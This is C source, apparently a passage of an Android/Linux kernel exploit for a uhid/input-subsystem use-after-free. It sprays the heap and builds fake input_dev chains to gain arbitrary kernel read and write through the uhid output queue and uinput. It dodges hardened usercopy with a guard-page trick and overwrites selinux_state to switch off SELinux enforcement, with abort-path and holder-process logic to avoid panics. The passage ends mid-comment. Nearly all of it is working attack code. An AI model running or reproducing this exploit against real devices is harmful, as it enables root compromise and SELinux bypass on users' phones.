static int pchain_re(struct pchain *pc, unsigned long long target,
                     unsigned etype, unsigned ecode, int evalue,
                     long respray_n) {
    unsigned char *pl = malloc(4096);
    unsigned char *sp = malloc(g_prof.spray_len);
    int rc = -1;

    if (fire_take() < 0)
        goto out;
    if (!pl || !sp || !pc->started)
        goto out;
    build_chain_payload(pl, pc->base, pc->slide, target,
                        (etype == EV_ABS) ? (pc->base + UHID_DATA_OFF + C_OFF_SCRATCH)
                                          : target,
                        etype, ecode, evalue);
    if (uhid_input2(pc->a->fd, pl, 1) < 0)
        goto out;
    usleep(1000);
    /* Clear the ring while the old skb still occupies the slot, so the
     * post-drain window before the spray stays as short as possible. */
    if (pc->oracle_live && pc->touch_known)
        trace_reset();
    spray_drain();
    build_chain_uaf(sp, g_prof.spray_len, pc->base);
    if (pc->oracle_live && pc->touch_known) {
        /* Every pad retrigger is preceded by an oracle-confirmed skb at
         * the captured touch pointer.  A blind report on a missed
         * respray calls input_event() on an unowned object. */
        unsigned char rep[2] = { 0x02, 0x02 };
        long cap = respray_n > 0 ? respray_n : (long)g_prof.spray_count;
        long total = 0;
        int hit = 0;

        if (cap < (long)g_prof.spray_burst_min)
            cap = (long)g_prof.spray_burst_min;
        if (trace_wr(TR_PATH "/tracing_on", "1") != 0)
            goto out;
        while (!hit && total < cap) {
            long k = (long)g_prof.spray_burst_step;

            if (k > cap - total)
                k = cap - total;
            if (spray_fire(k, sp) < 0)
                goto out;
            total += k;
            hit = oracle_spray_match(pc->touch_dev, -1);
            if (!hit && total < cap &&
                trace_wr(TR_PATH "/tracing_on", "1") != 0)
                goto out;
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        if (!hit) {
            PLOG("oracle retrigger unconfirmed t=%#llx depth=%ld\n",
                 target, total);
            goto out;
        }
        PLOG("oracle retrigger t=%#llx depth=%ld\n", target, total);
        /* One report can be dropped before it reaches the pad handler;
         * the pre-filled num_vals survives until a pass actually runs,
         * so a few repeats are free once the chain has executed. */
        for (int r = 0; r < 4; r++) {
            int prc = uhid_input_raw(pc->pad_fd, rep, sizeof(rep));

            PLOG("pad trigger r=%d fd=%d rc=%d\n", r, pc->pad_fd, prc);
            usleep(8000);
        }
        rc = 0;
    } else {
        /* No captured pointer: same interleave as the bootstrap fire, a
         * refire that lands on any round gets its chain walk from that
         * round's trigger. */
        unsigned char rep[2] = { 0x02, 0x02 };
        int rounds = (int)g_prof.spray_respray_rounds;

        if (rounds < 1)
            rounds = 8;
        /* Each blind report on a missed reclaim feeds whatever object owns
         * the slot to input_event(); the pre-filled entry survives a
         * dropped report, so a few reports cover the useful cases. */
        if (rounds > 3)
            rounds = 3;
        for (int r = 0; r < rounds; r++) {
            /* First round gets the full respray so every CPU receives
             * respray_n/ncpu (512 for 4096); later rounds only top up. */
            long k = (r == 0) ? respray_n : respray_n / rounds;

            if (k < (long)g_prof.spray_burst_min)
                k = (long)g_prof.spray_burst_min;
            if (g_spread_ms > 0
                    ? spray_spread(k, g_spread_ms / rounds, sp) < 0
                    : spray_fire(k, sp) < 0)
                goto out;
            (void)uhid_input_raw(pc->pad_fd, rep, sizeof(rep));
            usleep(8000);
        }
        usleep(150000);
        rc = 0;
    }
out:
    free(sp);
    free(pl);
    return rc;
}

/* One dance fire that writes {EV_PWR, code, value} at `target` through the
 * persistent chain (full drain + respray: one chain write per spray). */
static int g_outq_primed;
static int pc_write(struct pchain *pc, unsigned long long target,
                    unsigned ecode, int evalue, long spray_n) {
    /* outq[0] must look like a stale kernel pointer before the -2 trick can
     * rebuild a full 64-bit target in it.  A drained anchor leaves it NULL,
     * so plant the high half first (bytes 4..7 = base's direct-map window). */
    if (!g_outq_primed) {
        unsigned hi16 = (unsigned)((pc->base >> 32) & 0xffff);

        if (pchain_re(pc, pc->base + UHID_OUTQ_OFF + 2, EV_PWR, hi16,
                      0xffff, spray_n) < 0)
            return -1;
        g_outq_primed = 1;
    }
    int rc = pchain_re(pc, target, EV_PWR, ecode, evalue, spray_n);
    spray_drain();
    return rc;
}

/* --- uinput-triggered persistent chain --------------------------------
 *
 * The pad report path can only re-arm the fake dev that lives in the
 * reclaimed skb, and input_event_dispose() resets that dev's num_vals to 0
 * after every pass; each chain write therefore needs a fresh reclaim.
 *
 * Once a uinput input_dev - whose events are fully controlled from
 * userspace - has dev->grab = H, the trigger is just a write(2) on
 * /dev/uinput: the input core passes the injected EV_PWR/EV_ABS value
 * straight to the anchor's fake handle.  Only the two grab halves still
 * need the pad chain; every later write rewrites the anchor chain with
 * UHID_INPUT2 and injects one event, with no UAF and no respray.
 *
 * EV_ABS chain writes rotate through several absolute axes because the
 * uinput input_dev keeps its own input_absinfo[code].value and the input
 * core drops an EV_ABS event whose value equals the stored one.  The
 * fake D's absinfo base is shifted by -code*sizeof(input_absinfo), so
 * absinfo[code].value still lands exactly on the requested target.
 *
 * EV_SYN chain writes send a leading EV_PWR value (dropped by D's evbit)
 * followed by SYN_REPORT; the uinput flush then passes the sync record,
 * whose 8-byte input_value is all zero, to the fake handle.
 */
static int g_uin_fd = -1;
static int g_uchain;

/* Abort-path SELinux restore: the armed-failure exit used to leave
 * selinux_state.initialized = 0 behind.  A *running* system whose policy looks
 * "not initialized" floods unknown-SID messages, init cannot set properties,
 * system_server dies minutes later and the userspace reboot never completes —
 * the device fades to a black screen with no panic. */
static struct pchain *g_abort_pa;
static unsigned long long g_abort_sel;
static long g_abort_spray_n;
static unsigned char g_abort_prev[16];
static int g_abort_armed;
static unsigned g_abs_rot;
static unsigned g_abs_axis[32];
static int g_abs_val[32]; /* uinput input_dev absinfo[axis].value mirror */
static unsigned g_nabs;

static int uinput_trigger_open(void) {
    struct uinput_setup us;
    int fd;
    unsigned c;

    fd = open("/dev/uinput", O_RDWR | O_NONBLOCK | O_CLOEXEC);
    if (fd < 0) {
        PLOG("uinput open failed: %s\n", strerror(errno));
        return -1;
    }
    if (ioctl(fd, UI_SET_EVBIT, EV_PWR) < 0 ||
        ioctl(fd, UI_SET_EVBIT, EV_ABS) < 0) {
        PLOG("uinput evbit failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    (void)ioctl(fd, UI_SET_EVBIT, EV_SYN);
    g_nabs = 0;
    for (c = 0; c < 32; c++) {
        if (ioctl(fd, UI_SET_ABSBIT, c) == 0)
            g_abs_axis[g_nabs++] = c;
    }
    if (g_nabs < 8) {
        PLOG("uinput abs axes only %u\n", g_nabs);
        close(fd);
        return -1;
    }
    memset(&us, 0, sizeof(us));
    us.id.bustype = BUS_VIRTUAL;
    us.id.vendor = WACOM_VID;
    us.id.product = 0x9941;
    snprintf((char *)us.name, sizeof(us.name), "wacom-chain-trigger");
    if (ioctl(fd, UI_DEV_SETUP, &us) < 0 ||
        ioctl(fd, UI_DEV_CREATE) < 0) {
        PLOG("uinput create failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    usleep(50000);
    g_uin_fd = fd;
    g_abs_rot = 0;
    memset(g_abs_val, 0, sizeof(g_abs_val));
    PLOG("uinput trigger fd=%d axes=%u\n", fd, g_nabs);
    return 0;
}

static int uinput_send(unsigned type, unsigned code, int value) {
    struct input_event ev[2];

    memset(ev, 0, sizeof(ev));
    ev[0].type = (unsigned short)type;
    ev[0].code = (unsigned short)code;
    ev[0].value = value;
    ev[1].type = EV_SYN;
    ev[1].code = SYN_REPORT;
    ev[1].value = 0;
    return write(g_uin_fd, ev, sizeof(ev)) == (ssize_t)sizeof(ev) ? 0 : -1;
}

/* One chain write with no reclaim: rewrite the anchor chain, then inject
 * the event that drives it.  `etype` is EV_PWR (8-byte input_value at
 * target), EV_ABS (4-byte absinfo store at target) or EV_SYN (8-byte zero
 * record at target). */
static int uchain_re(struct pchain *pc, unsigned long long target,
                     unsigned etype, unsigned ecode, int evalue) {
    unsigned char *pl = malloc(4096);
    unsigned long long scratch = pc->base + UHID_DATA_OFF + C_OFF_SCRATCH;
    unsigned axis = 0;
    int rc = -1;

    if (!pl)
        return -1;
    if (!g_uchain || !pc->started)
        goto out;
    if (etype == EV_ABS) {
        axis = g_abs_axis[g_abs_rot++ % g_nabs];
        /* The uinput input_dev drops an EV_ABS event whose value equals
         * its own absinfo[axis].value, so a zero store on a fresh axis
         * would never reach the chain.  Preload a different value into
         * that axis with a harmless scratch write first. */
        if (g_abs_val[axis] == evalue) {
            int prime = evalue ^ 0x5a5a5a5a;

            build_chain_payload_ex(pl, pc->base, pc->slide, scratch,
                                   scratch, EV_ABS, axis, prime, axis);
            if (uhid_input2(pc->a->fd, pl, 1) < 0)
                goto out;
            usleep(1000);
            if (uinput_send(EV_ABS, axis, prime) < 0)
                goto out;
            g_abs_val[axis] = prime;
            usleep(1000);
        }
        build_chain_payload_ex(pl, pc->base, pc->slide, target, scratch,
                               EV_ABS, axis, evalue, axis);
        if (uhid_input2(pc->a->fd, pl, 1) < 0)
            goto out;
        usleep(1000);
        if (uinput_send(EV_ABS, axis, evalue) < 0)
            goto out;
        g_abs_val[axis] = evalue;
    } else if (etype == EV_PWR) {
        build_chain_payload(pl, pc->base, pc->slide, target, target,
                            EV_PWR, ecode, evalue);
        if (uhid_input2(pc->a->fd, pl, 1) < 0)
            goto out;
        usleep(1000);
        if (uinput_send(EV_PWR, ecode, evalue) < 0)
            goto out;
    } else if (etype == EV_SYN) {
        struct input_event ev[2];

        build_chain_payload(pl, pc->base, pc->slide, target, target,
                            EV_SYN, ecode, evalue);
        if (uhid_input2(pc->a->fd, pl, 1) < 0)
            goto out;
        usleep(1000);
        /* D's evbit admits only EV_SYN; the leading EV_PWR value is
         * dropped but forces the uinput flush to pass the SYN_REPORT
         * record, which is the 8-byte zero write at target. */
        memset(ev, 0, sizeof(ev));
        ev[0].type = EV_PWR;
        ev[1].type = EV_SYN;
        ev[1].code = SYN_REPORT;
        if (write(g_uin_fd, ev, sizeof(ev)) != (ssize_t)sizeof(ev))
            goto out;
    } else {
        goto out;
    }
    usleep(1000);
    rc = 0;
out:
    free(pl);
    return rc;
}

/* 4-byte EV_ABS store at a kernel object whose +12 dword is non-zero.
 *
 * input_handle_abs_event() defuzzes before storing: it reads the fuzz dword
 * at (absinfo + 0xc) and drops the event when
 *     value < old - fuzz/2  ||  value > old + fuzz/2
 * (6.18 disassembly, 0xe1a924..0xe1a94c: ldr w12,[x11,#0xc]; asr; cmp; b.le/b.lt).
 *
 * On selinux_state that dword is not ours:
 *   6.18  +12 = policycap[10]              (0x01010101 on PYB110, all caps on)
 *   6.6   +12 = past the 8 policycap bytes (0, which is why 6.6 never showed it)
 *   older layouts may place a non-zero netlink bit there.
 *
 * So a plain EV_ABS store of 0 into the enforcing byte is filtered out and the
 * chain looks like it "missed" -- Yunnijian hit exactly this on PYB110 and had
 * to switch to an 8-byte EV_SYN zero record.  Older layouts with a non-zero
 * netlink bit arm the same filter, which can make the permissive write land
 * only some of the time.
 *
 * Fix: zero the fuzz dword first with a 4-byte store at target+12, then do the
 * real store.  Zeroing +12 on selinux_state costs one policycap/netlink bit;
 * it is restored by the head write that follows, and it is not load-bearing
 * for the permissive window itself.
 *
 * Returns 0 when both stores went through. */
static int uchain_abs_defuzz(struct pchain *pc, unsigned long long target,
                             unsigned ecode, int evalue) {
    if (uchain_re(pc, target + 12, EV_ABS, 0, 0) < 0)
        return -1;
    return uchain_re(pc, target, EV_ABS, ecode, evalue);
}

static int pchain_abs_defuzz(struct pchain *pc, unsigned long long target,
                             unsigned ecode, int evalue, long spray_n) {
    if (pchain_re(pc, target + 12, EV_ABS, 0, 0, spray_n) < 0)
        return -1;
    spray_drain();
    if (pchain_re(pc, target, EV_ABS, ecode, evalue, spray_n) < 0)
        return -1;
    spray_drain();
    return 0;
}

static int is_kptr(unsigned long long p) {
    return (p >> 48) == 0xffff && p != ~0ULL;
}

/*
 * capget() reads cred->cap_effective without dereferencing any cred
 * pointer other than the cred itself, so it is a safe probe while the
 * task's cred is being swapped (getuid() would deref cred->user_ns).
 */
#ifndef __NR_capget
#define __NR_capget 90 /* generic arm64 syscall table */
#endif

struct cap_hdr {
    uint32_t version;
    int pid;
};
struct cap_data {
    uint32_t effective, permitted, inheritable;
};

static int probe_caps(unsigned long long *eff) {
    struct cap_hdr hdr = { CAP_VERSION_3, 0 };
    struct cap_data data[2];
    memset(data, 0, sizeof(data));
    if (syscall(__NR_capget, &hdr, data) < 0)
        return -1;
    *eff = ((unsigned long long)data[1].effective << 32) | data[0].effective;
    return 0;
}

/* --- arbitrary read through the uhid output queue -------------------- */

/*
 * REMOVED ON PURPOSE -- the 4380-byte kernel read.
 *
 * uhid_char_read() copies min(count, sizeof(struct uhid_event)) bytes, so
 * read(fd, buf, 4380) always asks the kernel for a full 4380-byte
 * copy_to_user() regardless of how many bytes the caller wanted.  When
 * outq[tail] still points at a slab object from a previous chain write
 * (input_dev is kmalloc-2k, usersize 2048) that copy trips hardened usercopy:
 *
 *   kernel BUG at source/mm/usercopy.c:101
 *   COMM=tool | usercopy_abort+0x90 | stackhash ceec017c5184...
 *
 * measured 5 times on field devices (2026-12-02), one panic per run, identical
 * stack hash.  mm/usercopy.c:101 judges the REQUESTED length,
 * not what the object can spare, so no n-side clamp and no retry count can
 * make it safe -- only a short read can.
 *
 * Use outq_read_n(): the destination ends n bytes before a PROT_NONE page and
 * the count is n+1, so the kernel still takes the -EFAULT path (no kfree of
 * the target) while usercopy only ever sees n+1 bytes.
 *
 * This function is kept as a compile-time error so it cannot be reintroduced:
 * if a read starts returning garbage again, the fix is a verified write
 * primitive, never a longer copy.
 */
#define outq_read(a, out, n) \
    (outq_read_is_removed_use_outq_read_n, (int)(sizeof(*(out)) ? -1 : -1))

/* --- armed holders --------------------------------------------------- */

/*
 * Detached holder: record PARKED for this boot, drop the runner's stdio
 * pipe, and sleep forever with the armed descriptors open.  A PARKED
 * marker means this boot must not run another fire run.
 */
static void park_holder(void) __attribute__((noreturn));
static void park_holder(void) {
    int nul;

    (void)cve99491_parked_mark_in(g_run_dir);
    (void)setsid();
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    nul = open("/dev/null", O_RDWR);
    if (nul >= 0) {
        dup2(nul, 0);
        dup2(nul, 1);
        dup2(nul, 2);
        if (nul > 2)
            close(nul);
    }
    for (;;)
        pause();
}

/*
 * Stop a run that has already armed the outq: exiting would let
 * uhid_char_release() kfree() whatever outq[0] points at.  Fork a holder
 * that records PARKED and keeps the uhid fds; the parent exits so the adb
 * shell returns and the holder stays parked until the next reboot.
 */
/* Per-run proof that the outq was disarmed.  late-load.sh kills the armed
 * holder only when this file exists: the holder holds the anchor/pad fds, and
 * uhid_char_release() kfree()s every non-NULL outq slot, so killing it before
 * the disarm is a dangling-pointer kfree (measured: kernel panic).
 *
 * It cannot live in tool.log -- plog() opens with O_APPEND and never
 * truncates, so a previous boot's success would satisfy the gate forever.
 * main() unlinks it at startup; only a real disarm recreates it. */
static void disarm_mark(void) {
    char mk[256];
    int fd;

    snprintf(mk, sizeof(mk), "%s/DISARMED", g_run_dir);
    fd = open(mk, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd >= 0)
        close(fd);
    else
        PLOG("disarm marker write failed: %s\n", strerror(errno));
}

/* Returns 1 when the 12-byte selinux_state head is back, 2 when the abort
 * happened before the permissive step ever touched it (nothing to restore),
 * and 0 when every restore write failed.  The caller MUST NOT flip enforcing
 * back on a 0: that lands on "enforcing=1 with initialized=0", the worst
 * combination there is -- see the REMOVED note below.  A 2 also must not
 * print "restoring enforcing (was permissive)": nothing was ever permissive. */
static int sel_restore_head_best_effort(void);
static int restore_enforcing_try(void);

static void abort_armed_and_park(const char *why)
    __attribute__((noreturn));
static void abort_armed_and_park(const char *why) {
    pid_t pid;

    /* Restore the policy head first: leaving initialized=0 turns the rest of
     * this boot into a slow death (unknown-SID flood -> black screen).
     *
     * head_ok gates the enforcing flip below.  When every restore write
     * failed, initialized is still 0 and flipping enforcing back on would
     * produce "enforcing=1 with initialized=0" -- the worst combination there
     * is (see the REMOVED note below).  Leaving enforcing at 0 keeps the
     * device usable until a reboot. */
    int head_ok = sel_restore_head_best_effort();

    printf("[-] %s\n", why);
    PLOG("armed failure: %s\n", why);
    fflush(NULL);
    oracle_shutdown();
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);

    pid = fork();
    if (pid == 0)
        park_holder();
    if (pid > 0) {
        /* Flip enforcement back only now: doing it before the fork would deny
         * this kernel-SID process its own writes and swallow the log. */
        /* Print *before* flipping enforcement: once enforcing is back on, this
         * process (still SECINITSID_KERNEL) is denied its own stdout writes, so
         * anything printed after the flip would disappear. */
        if (head_ok == 1) {
            printf("[*] abort: restoring enforcing (was permissive)\n");
            fflush(NULL);
            (void)restore_enforcing_try();
        } else if (head_ok == 2) {
            printf("[*] abort before the permissive step; policy untouched\n");
            PLOG("abort pre-permissive, policy untouched\n");
        } else {
            printf("[!] abort: head NOT restored, enforcing left at 0 "
                   "(reboot to recover)\n");
            PLOG("abort: enforcing left 0 (head restore failed)\n");
        }
        fflush(NULL);
        _exit(1);
    }

    /* fork failed: log it, restore enforcing if the permissive step was
     * armed, and keep the fds in this process rather than risk the release
     * path. */
    if (pid < 0) {
        printf("[!] abort: holder fork failed: %s\n", strerror(errno));
        PLOG("abort: holder fork failed: %s\n", strerror(errno));
        if (head_ok == 1) {
            printf("[*] abort: restoring enforcing (was permissive)\n");
            fflush(NULL);
            (void)restore_enforcing_try();
        } else if (head_ok == 2) {
            printf("[*] abort before the permissive step; policy untouched\n");
            PLOG("abort pre-permissive, policy untouched\n");
        } else {
            printf("[!] abort: head NOT restored, enforcing left at 0 "
                   "(reboot to recover)\n");
            PLOG("abort: enforcing left 0 (head restore failed)\n");
        }
        fflush(NULL);
    }
    park_holder();
}

/* --- one fire run per boot ---------------------------------------- */
/*
 * A second fire run on the same boot reuses slab state left by the first
 * one (freed 2k slots, stale chains) and is the easiest way to panic the
 * device.  Borrowed from CVE-2026-98260's lifecycle.h: leave a boot_id
 * marker and refuse to fire again until the device has rebooted.
 *
 * The same helper also consults the PARKED marker: a boot that still holds
 * an armed anchor refuses immediately.  PARKED itself is recorded right
 * before the first fire and again by every armed holder, so a run that
 * dies after arming still blocks the rest of the boot.  --force-fire
 * bypasses only the boot_id half; a PARKED boot always refuses.
 */
static int g_force_fire;

static int read_boot_id(char *out, size_t cap) {
    int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    ssize_t n;
    if (fd < 0)
        return -1;
    n = read(fd, out, cap - 1);
    close(fd);
    if (n <= 0)
        return -1;
    while (n > 0 && (out[n - 1] == '\n' || out[n - 1] == '\r' ||
                     out[n - 1] == ' '))
        n--;
    out[n] = 0;
    return 0;
}

/* 0 = clear to fire, 1 = this boot already fired, 3 = PARKED. */
static int fire_guard(void) {
    char cur[64], old[64];
    ssize_t m;
    int fd;
    int fired = 0;

    if (cve99491_parked_same_boot_in(g_run_dir)) {
        fprintf(stderr, "[-] PARKED: this boot already holds an anchor; "
                "reboot before another run\n");
        return 3;
    }
    if (read_boot_id(cur, sizeof(cur)) == 0) {
        fd = open(g_run_bootid, O_RDONLY | O_CLOEXEC);
        if (fd >= 0) {
            m = read(fd, old, sizeof(old) - 1);
            close(fd);
            if (m > 0) {
                old[m] = 0;
                fired = strcmp(old, cur) == 0;
            }
        }
        if (fired && !g_force_fire) {
            printf("[-] boot %s already ran a fire run\n", cur);
            printf("[-] reboot before retrying (or pass --force-fire)\n");
            return 1;
        }
        if (fired)
            printf("[!] boot %s already fired; --force-fire\n", cur);
        /* record this boot before arming anything */
        fd = open(g_run_bootid, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (fd >= 0) {
            (void)!write(fd, cur, strlen(cur));
            close(fd);
        }
    }
    return 0;
}

/* Kernel enforcement state as selinuxfs reports it: 0 permissive,
 * 1 enforcing, -1 when the file cannot be read. */
static int selinux_enforce_now(void) {
    char b[8];
    ssize_t n;
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    b[n] = 0;
    return b[0] == '0' ? 0 : 1;
}

/*
 * Best-effort enforcing restore for a failure after a permissive window was
 * opened.  The write is always safe for the chain state (it touches no
 * outq/cred memory), but the process may still carry its pre-swap real_cred:
 * copy_creds() derives fork children from real_cred, so the parent can lack
 * the uid/caps needed to write selinuxfs.  This attempt is only a safety net
 * and is logged.
 */
static int restore_enforcing_try(void) {
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
    ssize_t wr = -1;

    if (fd >= 0) {
        wr = write(fd, "1", 1);
        close(fd);
    }
    printf("[*] enforce restore attempt: write=%zd now=%d\n", wr,
           selinux_enforce_now());
    PLOG("enforce restore attempt write=%zd now=%d\n", wr,
         selinux_enforce_now());
    return wr == 1 && selinux_enforce_now() == 1 ? 0 : -1;
}

/* REMOVED: restore_enforcing_and_park().
 *
 * It flipped enforcing back FIRST and only then called
 * abort_armed_and_park(), which itself restores the policy head and flips
 * enforcing again.  Two problems, both order-dependent:
 *
 * 1. The head restore runs under enforcing.  sel_restore_head_best_effort()
 *    drives the chain (uhid + uinput writes) from a process whose SID is
 *    SECINITSID_KERNEL; with enforcing back on, those writes are denied, the
 *    restore reports "selinux head restore missed", and the boot is left in
 *    the worst combination there is: enforcing=1 with initialized=0 -- no
 *    permissive safety net and no working context translation.
 *
 * 2. enforcing is written twice, so the log showed one attempt before the
 *    abort and one after, which reads as two separate failures.
 *
 * abort_armed_and_park() already does the only correct order: restore the
 * head while still permissive, fork the holder, print, THEN flip enforcing.
 * Every former caller now calls it directly. */
#define restore_enforcing_and_park(why) \
    (restore_enforcing_and_park_is_removed_use_abort_armed_and_park, \
     abort_armed_and_park(why))

/*
 * Retarget the read anchor at tgt and read its first 64 bytes.  A missed
 * chain write leaves outq[0] on the previous target, so the previous
 * window repeats verbatim and is treated as a miss; `prev` is only
 * updated by the caller after it accepts the read.
 */
/* --- input_dev_list walk to the uinput trigger ------------------------ */

static unsigned long long ld64(const unsigned char *p) {
    unsigned long long v;

    memcpy(&v, p, 8);
    return v;
}

static unsigned short ld16(const unsigned char *p) {
    unsigned short v;

    memcpy(&v, p, 2);
    return v;
}

/*
 * Hardened usercopy rejects a copy_to_user() whose source is a slab
 * object outside that cache's usercopy whitelist.  The task_struct cache
 * only whitelists thread_struct, so "read task->files" through the outq
 * is impossible (usercopy_abort).  Slab reads therefore use a short
 * guarded copy: the destination ends n bytes before a PROT_NONE page and
 * the read count is n+1, so the kernel still takes the EFAULT path (no
 * kfree of the target) while the usercopy check only sees n+1 bytes.
 */
static unsigned char *g_short_page;

static int short_page_setup(void) {
    unsigned char *p;

    if (g_short_page)
        return 0;
    p = mmap(NULL, 8192, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED || !p) {
        g_short_page = NULL;
        return -1;
    }
    if (mprotect(p + 4096, 4096, PROT_NONE) != 0) {
        (void)munmap(p, 8192);
        g_short_page = NULL;
        return -1;
    }
    g_short_page = p;
    return 0;
}

static int outq_read_n(struct anchor *a, unsigned char *out, size_t n) {
    unsigned char *dst;
    ssize_t r;

    if (n == 0 || n > 4096 || short_page_setup() < 0)
        return -1;
    dst = g_short_page + 4096 - n;
    errno = 0;
    r = read(a->fd, dst, n + 1);
    if (r >= 0) {
        /* The kernel freed outq[0]; the target slot is gone. */
        PLOG("short read completed n=%zu\n", n);
        return -1;
    }
    if (errno == EAGAIN)
        return 1;
    if (errno != EFAULT)
        return -1;
    memcpy(out, dst, n);
    return 0;
}

/* One short target read through the pad chain; stale windows repeat the
 * previous target's first 16 bytes and are retried.
 *
 * g_read_allow_same makes the stale-window test optional for callers whose
 * target is a static object read twice in a row (the three selinux_state
 * words): there the bytes are SUPPOSED to match the previous read, and the
 * memcmp rejected a correct read, so every restore verification failed and
 * the run logged "head restored=0" forever (6.6 field runs since R30). */
static int g_read_allow_same;

static int pchain_read_n(struct pchain *pc, unsigned long long tgt,
                         unsigned char *prev, unsigned char *out, size_t n,
                         long spray_n) {
    size_t cmp = n < 16 ? n : 16;

    for (int i = 0; i < 6; i++) {
        if (pc_write(pc, pc->base + UHID_OUTQ_OFF - 2,
                     (unsigned)(tgt & 0xffff),
                     (int)((tgt >> 16) & 0xffffffff), spray_n) < 0)
            return -1;
        if (outq_read_n(pc->a, out, n) != 0)
            continue;
        if (g_read_allow_same || memcmp(out, prev, cmp) != 0)
            return 0;
    }
    return -1;
}

/* uinput-triggered short read: the EV_PWR record at outq-2 installs the
 * target pointer exactly like pc_write(), then the guarded copy reads it.
 * No pad trigger and no reclaim. */
static int uchain_read(struct pchain *pc, unsigned long long tgt,
                       unsigned char *prev, unsigned char *out, size_t n) {
    size_t cmp = n < 16 ? n : 16;

    for (int i = 0; i < 6; i++) {
        if (uchain_re(pc, pc->base + UHID_OUTQ_OFF - 2, EV_PWR,
                      (unsigned)(tgt & 0xffff),
                      (int)((tgt >> 16) & 0xffffffff)) < 0)
            return -1;
        if (outq_read_n(pc->a, out, n) != 0)
            continue;
        if (g_read_allow_same || memcmp(out, prev, cmp) != 0)
            return 0;
    }
    return -1;
}

/* Static/per-cpu reads after the uinput trigger is armed: no reclaim.
 * Any uinput-chain failure disables it and falls back to the pad chain. */
static int read_static(struct pchain *pc, unsigned long long tgt,
                       unsigned char *prev, unsigned char *out, size_t n,
                       long spray_n) {
    int rc;
    int logit = getenv("CVE99491_KREAD_LOG") != NULL;
    const char *src = "pad";

    if (g_uchain) {
        src = "uin";
        for (int t = 0; t < 3; t++) {
            if (uchain_read(pc, tgt, prev, out, n) == 0)
                return 0;
        }
        /* Do NOT latch g_uchain = 0 here.  A single miss is usually a stale
         * window or a lost report, not a dead chain; latching it downgraded
         * the whole rest of the run to the pad chain, and the pad chain used
         * to copy a full 4380-byte uhid_event out of slab objects (usercopy
 * abort -> kernel BUG).  Fall back for this read only. */
        PLOG("uchain read miss tgt=%#llx (pad chain, this read only)\n", tgt);
    }
    if (n == 0 || n > 4096) {
        if (logit)
            PLOG("kread tgt=%#llx n=%zu src=%s rc=badsize\n", tgt, n, src);
        return -1;
    }
    /* Pad-chain fallback uses the guarded short copy (count = n+1, buffer
     * ends n bytes before a PROT_NONE page) so the usercopy check only ever
     * sees n+1 bytes of the source object.  CVE99491_KREAD_LOG=1 records
     * every read so a crash still tells us the last object touched. */
    rc = pchain_read_n(pc, tgt, prev, out, n, spray_n);
    if (logit)
        PLOG("kread tgt=%#llx n=%zu src=%s rc=%d\n", tgt, n, src, rc);
    return rc;
}

/*
 * Put selinux_state's 12-byte head back from a failure path.  Same constants as
 * the success path (enforcing stays off; initialized=1 plus the policycap /
 * android-netlink bytes a live system needs).  Every step tolerates failure: a
 * missed chain write must never turn an abort into a panic.
 */
static int sel_restore_head_best_effort(void) {
    unsigned w[3];
    int i, k;

    if (!g_abort_armed || g_abort_pa == NULL || g_abort_sel == 0)
        return 2;   /* never armed: the head was not touched, nothing to restore */

    /* Build the head to write from the values saved at the permissive step:
     * forcing initialized=1 by *offset* works on every layout (e.g. 6.6: +1,
     * older layouts: +2).  The old hard-coded 0x01010100 was 6.6-only.
     *
     * Words 1 and 2 are only filled from a head that was really read back;
     * otherwise the write loop skips them via g_sel_word_mask.  The previous
     * else-branch wrote 0x01000001 / 0x01010000 unconditionally, which on
     * older layouts lands on policycap[2..5] and the android netlink bits with
     * 6.6-shaped values. */
    {
        int io = (int)g_prof.selinux_initialized_off;
        unsigned char *hb = (unsigned char *)w;

        w[0] = g_sel_orig_ok ? g_sel_orig : 0x01010101u;
        w[1] = g_sel_orig2;
        w[2] = g_sel_orig3;
        /* Restore semantics: put the SAVED bytes back verbatim (enforcing
         * included -- an abort must leave the system enforcing again), and
         * only force initialized on.  Forcing enforcing to 0 here was wrong:
         * it left the device permissive after a refusal (field: "enforce
         * restore attempt write=-1 now=0"). */
        if (io >= 0 && io < 12) hb[io] = 1;   /* policy must look loaded */
    }

    for (i = 0; i < 3; i++) {
        int r = 0;

        for (k = 0; k < 3; k++) {
            /* Only words the head was actually read for may be written.  A
             * guessed policycap[] is worse than an untouched one. */
            if (!(g_sel_word_mask & (1u << k)))
                continue;
            /* Defuzz: +12 of each word's target is inside selinux_state's
             * policycap / netlink area, so a plain EV_ABS store is filtered
             * out when that dword is non-zero (e.g. 6.18 policycap[10] or an
             * android netlink bit).  See uchain_abs_defuzz(). */
            if (g_uchain) {
                r = uchain_abs_defuzz(g_abort_pa, g_abort_sel + 4 * k, 0,
                                      (int)w[k]);
                if (r < 0) {
                    g_uchain = 0;
                    r = pchain_abs_defuzz(g_abort_pa, g_abort_sel + 4 * k, 0,
                                          (int)w[k], g_abort_spray_n);
                }
            } else {
                r = pchain_abs_defuzz(g_abort_pa, g_abort_sel + 4 * k, 0,
                                      (int)w[k], g_abort_spray_n);
            }
            if (r < 0)
                break;
        }
        if (r < 0)
            continue;
        usleep(1000);
        /* No read-back: a chain read here can land on a small slab object and
         * trip hardened usercopy (kernel BUG at mm/usercopy.c:101 — that is
         * exactly how field devices died).  The three writes going through is
         * the only signal we can trust. */
        printf("[*] selinux head written = %#x %#x %#x\n", w[0], w[1], w[2]);
        PLOG("selinux head written %#x %#x %#x\n", w[0], w[1], w[2]);
        g_abort_armed = 0;
        return 1;

    }
    printf("[*] selinux head restore missed (all writes failed)\n");
    PLOG("selinux head restore missed\n");
    /* initialized is still 0.  The caller must leave enforcing at 0: flipping
